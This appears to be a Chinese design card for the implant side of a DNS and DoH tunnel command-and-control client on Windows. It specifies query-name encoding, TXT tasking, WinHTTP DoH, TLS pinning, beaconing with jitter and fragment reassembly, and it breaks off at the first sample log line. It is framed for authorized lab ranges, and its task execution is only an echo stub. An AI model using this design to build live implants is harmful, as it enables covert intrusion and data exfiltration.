# DNS 与 DoH 隧道客户端（DnsQuery_A / WinHTTP）
语言/运行时：C++17（MSVC x64；本机以 MinGW-w64 `g++ 16.1.0` 做语法检查、链接与离线自测） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：MSVC 19.3x（VS 2022 17.x 工具集）`cl`、Windows SDK 10.0.22621（`windns.h`、`windnsdef.h`、`winhttp.h`、`wincrypt.h`、`bcrypt.h`）、`dnsapi.lib`、`winhttp.lib`、`ws2_32.lib`、`crypt32.lib`、`bcrypt.lib`、系统自带 `dnsapi.dll` 与 `winhttp.dll` ｜ 前提与权限：仅自建域/本地解析器与已授权隔离靶场；DoH 只对自建端点或明确授权的测试解析器；传统 DNS 模式要求靶场网卡配置的系统解析器列表包含 `<RESOLVER_IP>`（`DnsQuery_A` 的 `pExtra` 必须为 `NULL`，不能按次指定服务器），`<TUNNEL_DOMAIN>` 及其子域委派到自建权威/测试解析器；普通用户权限即可，不写注册表、不安装服务 ｜ 动作：传统 DNS 用 `DnsQuery_A` 按 `<CHUNK_SIZE>` 逐块查询 `<seq>-<total>.<idx>-<count>.<base32>.<TUNNEL_DOMAIN>` 的 TXT 记录并解析 `DNS_RECORDA` 的 `DNS_TXT_DATA` 多字符串与 `DNS_A_DATA` 4 字节短确认；DoH 用 WinHTTP `WinHttpOpenRequest(POST, https)` + `WinHttpSendRequest`（`Content-Type: application/dns-message`；GET 用 `?dns=<base64url>`）发送 wire-format 查询，自校验 TLS 证书（`<TLS_CA>` 独占信任锚与/或 `<TLS_PIN_SHA256>` 指纹），解析 DNS 响应；按 D03 信封校验、按 `(sid,tid,seq,total)` 重组（乱序、重复幂等、120 秒超时、≤1024 片、≤64 MiB），`beacon` → `task` → echo 骨架 → `result`，可重试错误最多查询 3 次 ｜ 占位符：`<TUNNEL_DOMAIN>`、`<RESOLVER_IP>`、`<CHUNK_SIZE>`、`<DOH_URL>`、`<MAX_FRAME>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<LOG_LEVEL>`、`<TLS_CA>`、`<TLS_PIN_SHA256>`、`<SESSION_ID>` ｜ 证据状态：文档核对；本机用 MinGW-w64 `g++ 16.1.0` 链接编译通过并跑离线 `--selftest`（118 项全过）与无网参数分支，未用 MSVC `cl` 编译，未联网、未在隔离靶场端到端实测

## 用途、输入与输出

本卡是自研 DNS 与 DoH 隧道客户端（植入体侧）的最小可编译骨架，对应需求行 R-C2X-12，与 [协议与帧格式约定](../协议与帧格式约定.md)（D03）、[server/API契约](../server/API契约.md)（D04）第 9、10.1 节对齐，并与按同一标签布局实现权威/测试解析器的服务端卡（R-C2X-61、R-C2X-96）配对。程序按 `--mode` 在两种承载之间切换，信封字段、退出码与日志不变：

- **传统 DNS（`--mode dns`，默认）**：`DnsQuery_A(qname, DNS_TYPE_TEXT, DNS_QUERY_BYPASS_CACHE | DNS_QUERY_NO_HOSTS_FILE | DNS_QUERY_TREAT_AS_FQDN, NULL, &records, NULL)` 逐块查询 TXT → 遍历 `DNS_RECORDA` 链表，把 `DNS_TYPE_TEXT` 的 `Data.TXT.pStringArray[0..dwStringCount-1]` 按序拼成一条记录（对应 TXT RDATA 内的多个 `<character-string>`），收集 `DNS_TYPE_A` 的 4 字节 `Data.A.IpAddress` 作短确认 → `DnsRecordListFree(records, DnsFreeRecordList)`。解析器取自系统网络配置（靶场网卡 DNS 必须是 `<RESOLVER_IP>`）；`TC` 截断时由系统解析器按标准查询语义改用 TCP 53 重试。
- **DoH（`--mode doh`）**：`WinHttpOpen`（`WINHTTP_ACCESS_TYPE_NO_PROXY`、UA `CSKF-Lab-DoHTunnel/1.0`）→ `WinHttpSetTimeouts(5000, 5000, 10000, 15000)` → 每次查询 `WinHttpConnect` + `WinHttpOpenRequest(POST 或 GET, WINHTTP_FLAG_SECURE | WINHTTP_FLAG_REFRESH)` → `WinHttpSendRequest`（POST 体为未编码的 DNS wire-format 查询，头 `Accept` / `Content-Type: application/dns-message`；GET 把同一 wire 消息做无填充 base64url 放进 `?dns=`）→ `WinHttpReceiveResponse` → 自校验对端证书（`<TLS_CA>` 与/或 `<TLS_PIN_SHA256>`，失败即 `E_VERIFY`，不读响应体）→ `WinHttpQueryHeaders` 读状态码与 `Content-Type` → `WinHttpReadData` 读到 0 字节（上限 65535 字节）→ `parse_dns_response` 解析 DNS 线缆响应。

两种模式的上行查询、下行应答都按 D03 信封解释：查询名里是出站信封分片的 Base32 块，应答 TXT 里是下行的 `task`/`ack`/`error` 信封（或 `register` 响应 JSON，见保留差异）。主循环每轮：按 `ts` 构造 `beacon` 信封（`tid=""`、`seq=0`、`total=1`、`enc=json`）→ 切块逐块查询（每块失败按可重试性最多试 3 次）→ 收集各块应答的 TXT 与 A 字节 → TXT 记录解码、严格校验、校验 `sid` 后交给重组器 → 收齐的 `task` 交内置 echo 骨架并立刻用同样的 TXT 查询回传 `result`（或对非法任务回 `error`）→ 处理回传应答带来的 `ack`/`error` → 按 `beacon_interval ×（1 ± jitter/100）` 休眠到下一轮。

任务执行在本卡中是**占位骨架**：`echo` 把 `args` 用单个空格拼接为输出，回 `result`（`rc=0`、`err=E_OK`、`enc=utf8`）；其它命令不创建进程、不执行，回 `result`（`rc=1`、`err=E_ARG`，说明 `unsupported command in skeleton`）；`task` 的 `data` 不是合法任务 JSON 时回 `error` 信封（`rc=1`、`E_ARG`）。真正的命令执行由 R-C2X-130 接入，替换 `process_task_skeleton` 中的 echo 分支即可，DNS/DoH 收发、标签编码、重组与重传逻辑不变。

边界：仅用于自建域、本地解析器与已授权隔离靶场；DoH 只对自建端点或明确授权的测试解析器使用，不针对公共递归解析器，不把隧道流量伪装或混入第三方解析服务，也不规避审计。编译默认值只指向 `127.0.0.1`、`t.lab.test` 与 `https://127.0.0.1:8443/dns-query`，文中不含真实域名、真实解析器地址、凭据与密钥。程序只读配置与 `<TLS_CA>` 文件，不写磁盘文件（日志写 `stderr`），不写注册表、不安装服务、不调用 `CreateProcess`；不使用 HTTP 代理（`WINHTTP_ACCESS_TYPE_NO_PROXY`）。DNS 隧道本身高度可见（高频子域查询、长且高熵的标签、TXT 应答），适合在靶场观察解析日志与检测规则，不是隐蔽通道。

### 需求行关键词与本卡实现的对应

| 需求行关键词 | 本卡落实 |
| --- | --- |
| `DnsQuery_A` 查询子域 → 解析 TXT/A | `classic_query()`：`DnsQuery_A(qname, DNS_TYPE_TEXT, DNS_QUERY_BYPASS_CACHE \| DNS_QUERY_NO_HOSTS_FILE \| DNS_QUERY_TREAT_AS_FQDN, NULL, &records, NULL)`；遍历 `DNS_RECORDA`，TXT 读 `Data.TXT.dwStringCount` / `pStringArray[i]`（每项按 NUL 结尾、最多读 255 字节），A 读 `Data.A.IpAddress` 4 字节；取最小 TTL；`DnsRecordListFree(records, DnsFreeRecordList)` |
| `WinHttpOpenRequest(POST application/dns-message)` + base64url | `doh_query()`：`WinHttpOpenRequest(POST, …, WINHTTP_FLAG_SECURE \| WINHTTP_FLAG_REFRESH)` → `WinHttpSendRequest` 带 `Accept: application/dns-message` 与 `Content-Type: application/dns-message`，请求体为 `build_dns_query()` 生成的 wire-format 查询；`--doh-method get` 时改用 `GET <path>?dns=<base64url 无填充>`（`b64url_encode_nopad`）；响应 `Content-Type` 必须为 `application/dns-message` |
| 序列号、分片重组、超时重传 | 查询名首标签 `<seq>-<total>` 即 D03 信封分片坐标，次标签 `<idx>-<count>` 为同一分片再按 `<CHUNK_SIZE>` 切块后的块序号与块数；`Reassembler` 按 `(sid, tid)` 建缓冲、按 `seq` 拼接，乱序可收、重复同内容幂等、重复异内容或头部冲突 `E_FRAG`、120 秒 `E_TIMEOUT`；`query_with_retry` 对可重试错误最多查询 3 次（首次 + 2 次重传，退避 500/1000 ms） |
| 自建域或本地解析器 | `<TUNNEL_DOMAIN>` 默认 `t.lab.test`（RFC 2606 保留 `.test`），`<RESOLVER_IP>` 默认 `127.0.0.1`；传统 DNS 模式启动时用 `DnsQueryConfig(DnsConfigDnsServerList, …)` 核对系统解析器列表包含 `<RESOLVER_IP>`，否则退出 1 并提示改靶场网卡 DNS 或改用 `--mode doh` |
| 检测：解析日志、到公共解析器的 DoH 连接、TXT/EDNS 异常 | 见「对应检测观测」；本卡不发送 EDNS0（`ARCOUNT=0`），观测点覆盖解析器日志、查询名结构、TXT 应答异常与 DoH 的 HTTPS/SNI/证书特征 |

### 协议设计与 D03/D04 对齐

- **查询名标签布局（本卡锁定，R-C2X-61/96 须按同一布局实现或在写卡时同步修订）**：`<seq>-<total>.<idx>-<count>.<data-label>…<TUNNEL_DOMAIN>`。`seq`/`total` 是 D03 信封分片坐标（`0 ≤ seq < total ≤ 1024`）；`idx`/`count` 是同一条信封分片的 JSON 字节按 `<CHUNK_SIZE>` 原始字节切块后的块序号与块数（`0 ≤ idx < count ≤ 1024`）；`data-label` 是每块原始字节按 RFC 4648 §6 做的 Base32，字母表 `A–Z2–7` 统一转小写（`a–z2–7`）、省略 `=` 填充，编码串每 63 字符切一个标签。不用大小写敏感的标准 Base64url 放进查询名：DNS 名字大小写不敏感（RFC 1035 §2.3.3），解析器可能改写大小写，Base32 大小写不敏感、解码时按大写字母处理，与 D03 §4.3 一致。示例：块内容为 3 字节 `foo`（小写 Base32 为 `mzxw6`）、该信封分片共 1 块时，查询名为 `0-1.0-1.mzxw6.t.lab.test`，只示意布局。
- **长度约束**：单个标签 1–63 字符；文本 FQDN ≤253 字符；线缆名（每个标签 1 字节长度 + 内容 + 根 0 字节）≤255 字节；单块原始字节 1–128（`<CHUNK_SIZE>` 上限，128 字节 Base32 后 205 字符 = 4 个标签）。`build_qname()` 每次构造都重新校验这些上限，`--chunk-size` 与 `<TUNNEL_DOMAIN>` 组合在最坏标签（`1023-1024.1023-1024` + 完整块 + 后缀）下装不进 253 字符时，配置阶段直接退出 1（`E_ARG`），不留到运行期。
- **记录类型与 D04 §10.1 语义**：上行（`beacon`、`result`、`error`）一律用 TXT 查询（QTYPE=16、QCLASS=IN）的查询名承载编码后的信封字节；下行（`task`、`ack`、`error`）一律读应答 TXT。上行查询的应答中若同时带回 A 记录，只把 4 字节 `IpAddress` 当短确认（`DEBUG dns.a_ack` 记录按大端拼出的首个 32 位值），不当作任务载荷；任务与结果不使用 A 记录。
- **TXT 多字符串**：RFC 1035 §3.3 允许一条 TXT RDATA 含多个 `<character-string>`（各前置 1 字节长度、内容 ≤255 字节）。`parse_dns_response()` 把同一条 TXT RR 的多个字符串按序拼成一条记录再交给信封解析（自检覆盖两条 255 字节字符串拼接成 510 字节）；`classic_query()` 通过 `pStringArray` / `dwStringCount` 做同样的拼接。被当作信封的 TXT 记录先 trim：以 `{` 开头按紧凑 JSON 解析；否则去掉空白后按严格 Base32 解码并要求结果以 `{` 开头；再尝试一次带填充的标准 Base64（兼容分支）；都不行记 `WARN txt.invalid`（`E_VERIFY`）丢弃。完整性由信封自身的 JSON 语法与字段校验保证，不额外加校验和。
- **空应答、NXDOMAIN 与 RCODE**：无任务按 D04 §10.1 返回空 TXT（无 TXT 记录或零长度字符串）或 NXDOMAIN（RCODE=3），两者都视为“本轮无任务”，不记错误；**SERVFAIL（RCODE=2）不得当作无任务**：DoH 下记 `E_INTERNAL` 并按可重试错误重传；传统 DNS 下 `DNS_ERROR_RCODE_SERVER_FAILURE` 同样记 `E_INTERNAL` 重传，`DNS_ERROR_TRY_AGAIN_LATER` 与 `ERROR_TIMEOUT` 记 `E_TIMEOUT` 重传。REFUSED（RCODE=5，`DNS_ERROR_RCODE_REFUSED`）按 D04 映射为 `E_AUTH`（退出码 4，不重试；若应答 TXT 里带 `error` 信封，则以信封的 `rc`/`err` 为准）。NOTIMP（4）为 `E_TYPE`，FORMERR 或其它 RCODE 为 `E_FRAME`。传统 DNS 的 `DNS_ERROR_RCODE_NAME_ERROR` 与 `DNS_INFO_NO_RECORDS` 都按无任务处理。
- **缓存、TTL 与重传**：`DnsQuery_A` 加 `DNS_QUERY_BYPASS_CACHE`（绕过本机解析器缓存，避免缓存旧应答）、`DNS_QUERY_NO_HOSTS_FILE`（不查 hosts）、`DNS_QUERY_TREAT_AS_FQDN`（不追加搜索后缀）；选项不含 `DNS_QUERY_WIRE_ONLY`、`DNS_QUERY_NO_RECURSION` 等，保持 `DNS_QUERY_STANDARD`（0）的“先 UDP、遇 TC 改 TCP 53、向配置的解析器递归”的行为。递归解析器与权威侧的缓存无法由客户端绕过：D04 §10.1 要求动态应答 TTL 为 0 或 ≤5 秒，程序对每条应答取 TXT/A 记录的最小 `dwTtl`/TTL，大于 5 秒记 `WARN dns.ttl`（提示解析器可能回旧分片），但不擅自丢弃应答（丢弃与否取决于服务端 TTL 配置与靶场解析器行为）。重传只针对单块查询的超时/临时失败：`doh_query` 的 12002 超时、`E_NET`（12007/12029/12030 及未知 WinHTTP 错误）、`E_INTERNAL`（SERVFAIL/5xx）、`E_RATE_LIMIT`（429）、`E_TIMEOUT`，以及 DoH 应答意外置 TC 位（`E_FRAME` 且可重试）；12175/自校验失败（`E_VERIFY`）、12015/401/403/REFUSED（`E_PERM`/`E_AUTH`）、404、406/415、NOTIMP、非法响应体不重试。每次重传前记 `WARN dns.retry` 并按 500 ms、1000 ms 等待（等待按 100 ms 分片可被 Ctrl+C 打断）。同一信封不同块之间不并行，按 `idx` 升序逐块查询。
- **DoH wire-format 查询（RFC 1035 §4.1、RFC 8484 §4.1）**：`build_dns_query(qname, qtype, id)` 输出 12 字节头 + QNAME + QTYPE(2) + QCLASS(2)，不压缩、不附加 EDNS0：`ID`（DoH 下固定 0，符合 RFC 8484“建议 0 以利缓存”；传统 DNS 由系统解析器自行填 ID）、`FLAGS=0x0100`（QR=0、OPCODE=0、AA=0、TC=0、RD=1、RA=0、Z=0、RCODE=0）、`QDCOUNT=1`、`ANCOUNT=NSCOUNT=ARCOUNT=0`；QNAME 各标签转小写后写 1 字节长度 + 内容，以 0 字节结尾；QTYPE=16（TXT）、QCLASS=1（IN）。自检用 RFC 8484 §4.1 的 `www.example.com` A 查询向量核对：33 字节、base64url 为 `AAABAAABAAAAAAAAA3d3dwdleGFtcGxlA2NvbQAAAQAB`（`www.example.com` 是 RFC 2606 保留文档域名，不是真实目标）。
- **DoH 请求与 base64url 的用途**：POST 时请求体就是未编码的 wire-format 查询字节，媒体类型 `application/dns-message`；GET 时把同一 wire 消息做 base64url（RFC 4648 §5：`-`、`_`、省略 `=` 填充）放进查询参数 `?dns=`，这是 RFC 8484 §4.1 为 GET 定义的唯一编码用途，不用于 POST 体。程序两种都实现：`<DOH_URL>` 原样作为 `WinHttpOpenRequest` 的对象（须以 `/` 开头，可带查询串），`--doh-method get` 时由 `build_doh_get_object()` 追加 `?dns=` 或 `&dns=`，`--doh-method post`（默认）原样使用路径。只接受 `200` 且 `Content-Type`（忽略大小写与 `;` 后参数）为 `application/dns-message` 的响应；按 RFC 8484 §4.2，非 2xx 不含 DNS 应答，按 HTTP 语义分类：`401` → `E_AUTH`（退出 4）、`403` → `E_PERM`（4）、`404` → `E_NOT_FOUND`（1）、`429` → `E_RATE_LIMIT`（2，可重试）、`5xx` → `E_INTERNAL`（2，可重试）、`406`/`415` → `E_TYPE`（3，不重试）、其它 → `E_NET`（2，不重试）。响应体超过 65535 字节或 DNS 报文解析失败 → `E_FRAME`；DNS 应答 ID 与查询（0）不符、QR=0、截断、压缩指针越界或环、TXT 字符串越过 RDATA、A 记录 RDATA 不是 4 字节都按 `E_FRAME` 处理。
- **TLS 证书校验（D04 §9.3）**：WinHTTP 栈在 `WinHttpSendRequest`/`WinHttpReceiveResponse` 期间完成握手；程序对请求句柄设 `WINHTTP_OPTION_SECURITY_FLAGS = SECURITY_FLAG_IGNORE_UNKNOWN_CA`，仅关闭“未知 CA”一项（主机名、有效期、用途等仍由栈检查），紧接着在读取任何响应内容之前用 `WinHttpQueryOption(WINHTTP_OPTION_SERVER_CERT_CONTEXT)` 取对端叶证书做自有校验：配置 `<TLS_PIN_SHA256>` 时用 BCrypt 计算叶证书 DER 的 SHA-256 并恒定时间比较（失败信息只回显前 12 位十六进制）；配置 `<TLS_CA>`（非空路径）时把 PEM 证书块载入内存存储，作为 `CERT_CHAIN_ENGINE_CONFIG.hExclusiveRoot` 独占信任锚（`CERT_CHAIN_CACHE_ONLY_URL_RETRIEVAL`，不联网取 AIA/CRL）重建链，并用 `CertVerifyCertificateChainPolicy(CERT_CHAIN_POLICY_SSL)` + `SSL_EXTRA_CERT_CHAIN_POLICY_PARA`（`AUTHTYPE_SERVER`、`pwszServerName` 为 `<DOH_URL>` 主机名）校验链、有效期、EKU 与主机名。两项都配置时必须同时通过；DoH 模式下二者都为空直接退出 1（`E_ARG`），没有跳过校验的开关，也不支持 `<INSECURE>`。校验失败记 `E_VERIFY`（退出 3）且不重试；证书材料（`<TLS_CA>` 读不到、无 PEM 块、Base64 非法）在启动时即退出 3（`E_VERIFY`）。注意：这一实现不是“只用独占根”替代系统信任库，WinHTTP 栈自己仍会用系统信任库尝试建链，独占根校验是叠加在握手之后的强制门槛，客户端不会因栈信任公共 CA 而放过 `<TLS_CA>`/指纹不符的对端。
- **D03 信封与重组**：`parse_envelope()` 按 D03 第 3、6 节逐项校验：长度超 `<MAX_FRAME>` → `E_FRAME`；JSON 必须是对象，拒绝 BOM、重复键、非法转义、前导零、尾随数据 → `E_JSON`；`v` 必须为整数 1 → `E_VERSION`；`type` ∈ `beacon`/`task`/`result`/`ack`/`error` → `E_TYPE`；`sid` 为 16 位小写十六进制（或 `error` 信封可为 `""`）、`tid` 为 16 位小写十六进制（`task`/`result` 必填）→ `E_ARG`；`seq`/`total` 为整数，`total` 1–1024、`0 ≤ seq < total` → `E_FRAG`；`enc` ∈ `utf8`/`json`/`b64`（`json` 不得分片，`utf8`/`b64` 的 `data` 必须是字符串）；`ts` 非负整数；`result`/`error` 必带 `rc`（0–4）与已知短码 `err`，`rc` 必须与 `err` 分类一致，`result` 的 `rc=0` 只能是 `E_OK`、`rc≠0` 不能是 `E_OK`，`error` 不能用 `E_OK`，否则 `E_ARG`。重组按 D03 §5.2：单片（`total=1`）直接交付；多片按 `(sid, tid)` 建缓冲，`type`/`enc`/`total` 与首片冲突 → `E_FRAG` 并丢弃缓冲；同一 `seq` 内容相同幂等忽略（`DEBUG reasm.dup`），内容不同 → `E_FRAG` 并丢弃；累计载荷超 64 MiB → `E_FRAG`；`0..total-1` 全部到齐才按 `seq` 升序拼接，`b64` 每片先用严格标准 Base64（RFC 4648 §4，必须带 `=` 填充，字母表外字符或填充位非 0 即拒绝）解码再拼接，解码失败 `E_VERIFY`；`utf8` 拼接后整体必须仍是合法 UTF-8，否则 `E_VERIFY`；从首片到达起 120 秒未收齐由 `sweep()` 清理并记 `WARN reasm.timeout`（`E_TIMEOUT`，退出码分类为 2，但只记日志不回执、不终止主循环），之后迟到的分片按新缓冲处理。下行 `beacon`/`result` 类型记 `DEBUG envelope.unexpected` 忽略。
- **任务、ack 与 error**：`task` 收齐后 `data` 必须能解析为 JSON 对象，`command` 为 1–128 字节非空字符串，`args` 可选、≤32 项、每项 ≤512 字节字符串，`timeout_s` 可选、1–3600 整数；不合法回 `error`（`rc=1`、`E_ARG`，`WARN task.invalid`）。`echo` 返回 `result`（`rc=0`、`E_OK`），其它命令返回 `result`（`rc=1`、`E_ARG`，`INFO task.handled` 带 `rc=1`）。同一 `tid` 的 `task` 再次到达时重发已缓存的 `result`（`INFO task.duplicate`，缓存最多 256 条，超出淘汰最早一条），不重复执行。`result` 用 `enc=utf8` 单分片按 TXT 查询回传，回传查询的应答 TXT 继续进入同一处理流程（最多 4 层，超过记 `WARN downlink.depth` 并丢弃余下消息）：`ack` 的 `data.received=true` 记 `INFO result.ok`（带 `task_state`），只有 `received_chunks` 记 `INFO result.partial`，两者都没有记 `WARN ack.invalid`；`error` 信封记 `server.error`，`E_AUTH`/`E_PERM` 立即以退出码 4 结束，`E_RATE_LIMIT` 在本轮后额外多等一个基础间隔（`WARN poll.rate_limited`），其它短码记录后继续。

输入：

- 配置：11 个占位符（见下表），按 D02 优先级 `命令行 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并。配置文件路径按 `--config` > `CSKF_CONFIG` > `./cskf.json`（宏 `CSKF_CONFIG_DEFAULT`）解析；显式指定但不可读退出 1（`E_ARG`），默认路径不存在则跳过文件层；配置文件超过 1 MiB、JSON 畸形、重复键、顶层非对象退出 3（`E_JSON`）；已知字段类型不符（数字字段写成字符串等）退出 3（`E_VERIFY`）；`CSKF_*` 数字环境变量不是十进制整数退出 3（`E_VERIFY`）；未知字段忽略并记 `WARN config.ignored_fields`。
- 命令行：`--config <path>`、`--mode dns|doh`、`--tunnel-domain`、`--resolver-ip`、`--chunk-size`、`--doh-url`、`--doh-method post|get`、`--max-frame`、`--beacon-interval`、`--jitter`、`--log-level`、`--tls-ca`、`--tls-pin-sha256`、`--session-id`，以及本卡自检选项 `--max-beacons N`（完成 N 轮后退出 0，0 表示持续运行）、`--selftest`（离线自检，不读配置、不联网，优先级高于其它参数）、`--help` / `-h`。
- 传统 DNS 对端：系统网络配置的 DNS 服务器列表（启动时核对包含 `<RESOLVER_IP>`）；查询名后缀为 `<TUNNEL_DOMAIN>`；应答由自建权威/测试解析器给出。
- DoH 对端：`<DOH_URL>`（`https://host[:port]/path[?query]`，默认 443 端口；主机为域名或 IPv4 字面量，不支持 IPv6 字面量、userinfo、片段与明文 `http://`）；服务端证书须被 `<TLS_CA>` 签发（或与 `<TLS_PIN_SHA256>` 一致），SAN/CN 与 URL 主机名匹配。

输出：

- 网络（传统 DNS）：对 `<RESOLVER_IP>` 的一组 TXT 查询，查询名形如 `0-1.<idx>-<count>.<base32 标签…>.<TUNNEL_DOMAIN>`（示意：`0-1.0-1.mzxw6.t.lab.test`，块为 3 字节 `foo`）；每块一次查询，失败按需重传。目标解析器端口 53，UDP 应答被截断（TC）时由系统解析器改用 TCP 53。
- 网络（DoH）：到 `<DOH_URL>` 主机与端口的 HTTPS 请求，`User-Agent: CSKF-Lab-DoHTunnel/1.0`、`Accept: application/dns-message`，POST 另带 `Content-Type: application/dns-message` 与 wire-format 请求体（GET 无请求体，`?dns=<base64url>`）；每次查询新建连接与请求句柄、读完即关（不复用长连接）。
- 日志：JSON Lines 写到 `stderr`（每行一个对象，UTF-8 无 BOM，字段按 D02 第 4 节：`ts`、`level`、`component` 固定为 `implant`、`event`、`session_id`、`task_id`、`rc`、`msg`，可选 `err`、`remote_addr`、`bytes`、`duration_ms`）；`msg` 与 `err` 截断到 256 字节；不写证书、密钥与完整任务输出；`<LOG_LEVEL>` 以下的日志不输出。
- 退出码：`0` 成功退出（`--max-beacons` 达到或 Ctrl+C/Ctrl+Break 正常停止），`1` 参数/配置错误（`E_ARG`、`E_NOT_FOUND`），`2` 网络错误或远端不可用（`E_NET`、`E_TIMEOUT`、`E_RATE_LIMIT`、`E_INTERNAL`），`3` 校验/解析/帧错误（`E_VERIFY`、`E_FRAME`、`E_JSON`、`E_VERSION`、`E_TYPE`、`E_FRAG`），`4` 权限/鉴权失败（`E_AUTH`、`E_PERM`）。

### 占位符、行内映射与配置注入

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 |
| --- | --- | --- | --- | --- |
| `<TUNNEL_DOMAIN>` | host，默认 `t.lab.test`（新增项，写法见下） | `tunnel_domain` | `CSKF_TUNNEL_DOMAIN` | `CSKF_TUNNEL_DOMAIN_DEFAULT` |
| `<RESOLVER_IP>` | ipv4，默认 `127.0.0.1`（新增项） | `resolver_ip` | `CSKF_RESOLVER_IP` | `CSKF_RESOLVER_IP_DEFAULT` |
| `<CHUNK_SIZE>` | uint32 原始字节，默认 `64`（1–128，新增项） | `chunk_size` | `CSKF_CHUNK_SIZE` | `CSKF_CHUNK_SIZE_DEFAULT` |
| `<DOH_URL>` | url，默认 `https://127.0.0.1:8443/dns-query`（新增项） | `doh_url` | `CSKF_DOH_URL` | `CSKF_DOH_URL_DEFAULT` |
| `<MAX_FRAME>` | uint32 字节，默认 `1048576`（1024–4194304） | `max_frame` | `CSKF_MAX_FRAME` | `CSKF_MAX_FRAME_DEFAULT` |
| `<BEACON_INTERVAL>` | uint32 秒，默认 `60`（1–86400） | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT` |
| `<JITTER>` | int 百分比，默认 `20`（0–90） | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT` |
| `<LOG_LEVEL>` | enum，默认 `INFO`（`DEBUG`/`INFO`/`WARN`/`ERROR`） | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` |
| `<TLS_CA>` | path，默认 `./certs/ca.crt`（≤260 字符；DoH 下与 `<TLS_PIN_SHA256>` 至少一项非空） | `tls_ca` | `CSKF_TLS_CA` | `CSKF_TLS_CA_DEFAULT` |
| `<TLS_PIN_SHA256>` | string，默认 `""`（64 位小写十六进制或空串） | `tls_pin_sha256` | `CSKF_TLS_PIN_SHA256` | `CSKF_TLS_PIN_SHA256_DEFAULT` |
| `<SESSION_ID>` | string，默认 `a1b2c3d4e5f60718`（16 位小写十六进制，不接受空串） | `session_id` | `CSKF_SESSION_ID` | `CSKF_SESSION_ID_DEFAULT` |

占位符补全说明（按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md) 第 2 节的命名规则；本任务只允许创建本卡，D02 第 2 节与 D18 术语表的登记由维护者合并）：

- `<TUNNEL_DOMAIN>` 为新增项：类型 host，默认 `t.lab.test`（RFC 2606 保留 `.test` 后缀，示例用 `*.lab.test`），1–253 字符，各标签 1–63 字符、仅 `[a-z0-9-]`、不以 `-` 开头或结尾，不带 `http://`、端口与路径；JSON 字段 `tunnel_domain`，环境变量 `CSKF_TUNNEL_DOMAIN`，编译期默认宏 `CSKF_TUNNEL_DOMAIN_DEFAULT`。
- `<RESOLVER_IP>` 为新增项：类型 ip，仅 IPv4 字面量，默认 `127.0.0.1`；传统 DNS 模式要求它出现在系统解析器列表里（`DnsQuery_A` 不能按次指定服务器），DoH 模式下不使用；JSON 字段 `resolver_ip`，环境变量 `CSKF_RESOLVER_IP`，编译期默认宏 `CSKF_RESOLVER_IP_DEFAULT`。
- `<CHUNK_SIZE>` 为新增项：类型 uint32，默认 `64`，范围 `1–128`（一个 QNAME 承载的原始信封字节数，DNS 专用，不是 D02 的 `<MAX_CHUNK>` 65536）；实际取值还受 `<TUNNEL_DOMAIN>` 长度约束，最坏标签装不进 253 字符时退出 1；JSON 字段 `chunk_size`，环境变量 `CSKF_CHUNK_SIZE`，编译期默认宏 `CSKF_CHUNK_SIZE_DEFAULT`。
- `<DOH_URL>` 为新增项：类型 url，默认 `https://127.0.0.1:8443/dns-query`（自建/已授权 DoH 端点，回环示例），只接受 `https://host[:port]/path[?query]`，1–512 字符，不含空白、控制字符、`@`、`#`、IPv6 字面量，端口 1–65535，缺省 443；JSON 字段 `doh_url`，环境变量 `CSKF_DOH_URL`，编译期默认宏 `CSKF_DOH_URL_DEFAULT`。
- `<TLS_CA>`、`<TLS_PIN_SHA256>`、`<LOG_LEVEL>`、`<MAX_FRAME>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<SESSION_ID>` 沿用 D02 第 2.2、2.3、2.4 节的类型与默认值。与 D02 通用的两处差异：本卡不使用 `<INSECURE>`（DoH 模式必须提供 `<TLS_CA>` 或 `<TLS_PIN_SHA256>`，没有跳过校验的开关）；日志固定写 `stderr`，不读 `log_file`（`<LOG_FILE>` 不在本卡占位符内）。
- `--mode`、`--doh-method`、`--max-beacons`、`--selftest`、`--help` 是本卡自定义的选项，不是 D02 占位符；`--config` 对应 D02 的 `<CONFIG_FILE>` 入口规则（`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`）。

配置文件示例（示例值均为隔离靶场回环值与示例域名，不是可部署配置；`tls_ca` 指向靶场自备测试 CA，含真实主机名或凭据的配置不得入库）：

```json
{
  "tunnel_domain": "t.lab.test",
  "resolver_ip": "127.0.0.1",
  "chunk_size": 64,
  "doh_url": "https://127.0.0.1:8443/dns-query",
  "max_frame": 1048576,
  "beacon_interval": 60,
  "jitter": 20,
  "log_level": "INFO",
  "tls_ca": "./certs/ca.crt",
  "tls_pin_sha256": "",
  "session_id": "a1b2c3d4e5f60718"
}
```
条件：仅用于已授权的自建域、本地解析器与单机回环/隔离靶场；`tunnel_domain` 只用 `*.lab.test` 等保留测试域名并把子域委派到自建权威或测试解析器；`doh_url` 只指向自建 DoH 端点或明确授权的测试解析器；`tls_ca` 只放靶场自备测试 CA，`tls_pin_sha256` 留空表示只做证书链校验，二者不得同时为空；含真实主机名、证书或凭据的配置文件不得入库。
检测/噪声：配置文件本身不是网络检测对象；若长期保存在磁盘上，Sysmon 11（FileCreate）只在创建/写入时留记录，需另行检查文件内容与权限；日志与配置不要放进版本库。

日志示例（实际字段与顺序；会话 ID、任务 ID、时间戳、解析器地址均为虚构示例值；前 8 行是 DoH 模式正常链路摘录，接着 2 行是传统 DNS 模式的查询与 TTL 告警摘录，最后 5 行是失败事件摘录，不表示连续发生）：

```jsonl
{"ts":"2026-12-22T08:00:00.101Z","level":"INFO","component":"implant","event":"config.loaded","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"config loaded: mode=doh tunnel_domain=t.lab.test chunk_size=64 max_frame=1048576 interval=60 jitter=20 log_level=INFO doh_method=post tls_pin=none tls_ca=./certs/ca.crt","remote_addr":"127.0.0.1:8443"}
